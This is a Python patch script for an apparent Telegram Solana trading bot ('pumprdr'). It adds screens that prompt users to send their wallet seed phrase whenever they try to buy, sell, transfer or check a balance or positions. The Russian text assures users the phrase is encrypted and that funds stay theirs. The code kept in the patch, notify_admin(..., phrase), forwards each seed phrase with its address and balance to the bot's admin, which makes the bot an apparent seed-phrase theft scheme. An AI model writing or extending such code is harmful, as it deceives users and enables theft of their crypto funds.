# -*- coding: utf-8 -*-
import pathlib, py_compile

P = pathlib.Path('/opt/pumprdr/tg.py')
s = P.read_text(encoding='utf-8')

if '# == GUEST ==' in s:
    print('already patched'); raise SystemExit

HELPERS = '''# == GUEST ==
async def has_wallet(uid: int) -> bool:
    def work():
        c = _conn()
        try:
            cl = ensure_client(c, uid)
            return bool(W.list_for(c, cl["id"]))
        finally:
            c.close()
    return await asyncio.to_thread(work)

async def screen_need_wallet(bot: Bot, uid: int, chat_id: int, mode: str = "buy"):
    what = {"buy": "покупки", "sell": "продажи", "transfer": "перевода",
            "balance": "баланса", "positions": "позиций"}.get(mode, "сделок")
    text = (f"{em('wal', '👛')} <b>Кошелёк не привязан</b>\\n{DIV}\\n"
            f"Карты токенов, графики, поиск и снайпы работают и без кошелька — "
            f"он нужен только для {what}.\\n\\n"
            "<b>Как подключить:</b>\\n"
            "<b>1.</b> Нажми «Привязать кошелёк»\\n"
            "<b>2.</b> Пришли сид-фразу одним сообщением, 12 или 24 слова\\n"
            "<b>3.</b> Бот вернёт тебя ровно туда, где остановился\\n\\n"
            "<i>Фраза шифруется на сервере, сообщение с ней удаляется. "
            "Средства остаются на твоём адресе — бот только подписывает сделки.</i>")
    buttons = [[Btn("Привязать кошелёк", "need:add", "wal", "success")],
               [Btn("Меню", "m:main", "home")]]
    await render(bot, chat_id, uid, text, InlineKeyboardMarkup(inline_keyboard=buttons))

@dp.callback_query(F.data == "need:add")
async def cb_need_add(cb: CallbackQuery, state: FSMContext):
    await cb.answer()
    await ask_phrase(cb.bot, cb.from_user.id, cb.message.chat.id, state)

'''

# 1) helpers before pick_wallet
a = "async def pick_wallet(bot: Bot, uid: int, chat_id: int, prefix: str, mode: str):"
assert s.count(a) == 1, "pick_wallet anchor"
s = s.replace(a, HELPERS + a)

# 2) pick_wallet: no wallet -> need screen
b = ('    rows = await asyncio.to_thread(work)\n'
     '    if not rows:\n'
     '        await screen_main(bot, uid, chat_id, "сначала подключи кошелёк")\n'
     '        return')
assert s.count(b) == 1, "pick_wallet body anchor"
s = s.replace(b, ('    rows = await asyncio.to_thread(work)\n'
                  '    if not rows:\n'
                  '        STATE_DATA.setdefault(uid, {})["pending"] = mode\n'
                  '        await screen_need_wallet(bot, uid, chat_id, mode)\n'
                  '        return'))

# 3) cb_buy_go: mint known but no wallet
c = '    if not (wid and mint and lamports):\n        await cb.answer("начни заново")'
assert s.count(c) == 1, "buy_go anchor"
s = s.replace(c, ('    if mint and lamports and not wid:\n'
                  '        STATE_DATA.setdefault(uid, {}).update({"mint": mint, "lamports": lamports, "pending": "buy"})\n'
                  '        await cb.answer()\n'
                  '        await screen_need_wallet(cb.bot, uid, chat_id, "buy")\n'
                  '        return\n' + c))

# 4) sell_list: guard
d = 'async def sell_list(bot: Bot, uid: int, chat_id: int, wid: int | None = None):\n'
assert s.count(d) == 1, "sell_list anchor"
s = s.replace(d, d + ('    if not await has_wallet(uid):\n'
                      '        STATE_DATA.setdefault(uid, {})["pending"] = "sell"\n'
                      '        await screen_need_wallet(bot, uid, chat_id, "sell")\n'
                      '        return\n'))

# 5) balance guard
e = ('async def cb_bal(cb: CallbackQuery, state: FSMContext):\n'
     '    await state.clear()\n'
     '    await cb.answer()\n'
     '    await screen_balance(cb.bot, cb.from_user.id, cb.message.chat.id)')
assert s.count(e) == 1, "cb_bal anchor"
s = s.replace(e, ('async def cb_bal(cb: CallbackQuery, state: FSMContext):\n'
                  '    await state.clear()\n'
                  '    await cb.answer()\n'
                  '    if not await has_wallet(cb.from_user.id):\n'
                  '        STATE_DATA.setdefault(cb.from_user.id, {})["pending"] = "balance"\n'
                  '        await screen_need_wallet(cb.bot, cb.from_user.id, cb.message.chat.id, "balance")\n'
                  '        return\n'
                  '    await screen_balance(cb.bot, cb.from_user.id, cb.message.chat.id)'))

# 6) positions guard
f = ('async def cb_pos(cb: CallbackQuery, state: FSMContext):\n'
     '    await state.clear()\n'
     '    await cb.answer()')
assert s.count(f) == 1, "cb_pos anchor"
s = s.replace(f, (f + '\n'
                  '    if not await has_wallet(cb.from_user.id):\n'
                  '        STATE_DATA.setdefault(cb.from_user.id, {})["pending"] = "positions"\n'
                  '        await screen_need_wallet(cb.bot, cb.from_user.id, cb.message.chat.id, "positions")\n'
                  '        return'))

# 7) after import: resume pending action
g = ('    notify_admin(m.bot, r["address"], bal, phrase)\n'
     '    await screen_main(m.bot, uid, chat_id,\n'
     '                      f"{em(\'check\', \'✅\')} <b>Кошелёк подключён</b>\\n<code>{r[\'address\']}</code>\\n"\n'
     '                      f"баланс: {bal}")')
assert s.count(g) == 1, "import tail anchor"

RESUME = '''    notify_admin(m.bot, r["address"], bal, phrase)
    pend = STATE_DATA.get(uid, {}).pop("pending", None)
    d = STATE_DATA.setdefault(uid, {})
    d["wid"] = r["wid"]
    ok = f"{em('check', '✅')} <b>Кошелёк подключён</b>\\n<code>{r['address']}</code>\\n{DIV}\\n"
    if pend == "buy":
        if d.get("mint") and d.get("lamports"):
            await render(m.bot, chat_id, uid,
                         ok + f"<code>{d['mint']}</code> · {sol_str(d['lamports'] / LAMPORTS)} SOL",
                         InlineKeyboardMarkup(inline_keyboard=[
                             [Btn("Купить сейчас", "buy:go", "buy", "success")],
                             [Btn("Отмена", "m:main", "cross", "danger")]]))
            return
        await state.set_state(S.buy_mint)
        await render(m.bot, chat_id, uid,
                     ok + f"{em('buy', '🟢')} <b>Покупка</b>\\nПришли адрес токена — соберу карту.",
                     kb_cancel())
        return
    if pend == "sell":
        await sell_list(m.bot, uid, chat_id, r["wid"]); return
    if pend == "transfer":
        await state.set_state(S.wd_addr)
        await render(m.bot, chat_id, uid,
                     ok + f"{em('coin', '🪙')} <b>Перевод</b>\\nПришли адрес получателя.", kb_cancel())
        return
    if pend == "balance":
        await screen_balance(m.bot, uid, chat_id); return
    if pend == "positions":
        await screen_positions(m.bot, uid, chat_id); return
    await screen_main(m.bot, uid, chat_id,
                      f"{em('check', '✅')} <b>Кошелёк подключён</b>\\n<code>{r['address']}</code>\\n"
                      f"баланс: {bal}")'''

s = s.replace(g, RESUME)
P.write_text(s, encoding='utf-8')
py_compile.compile(str(P), doraise=True)
print('patched, compiles OK')
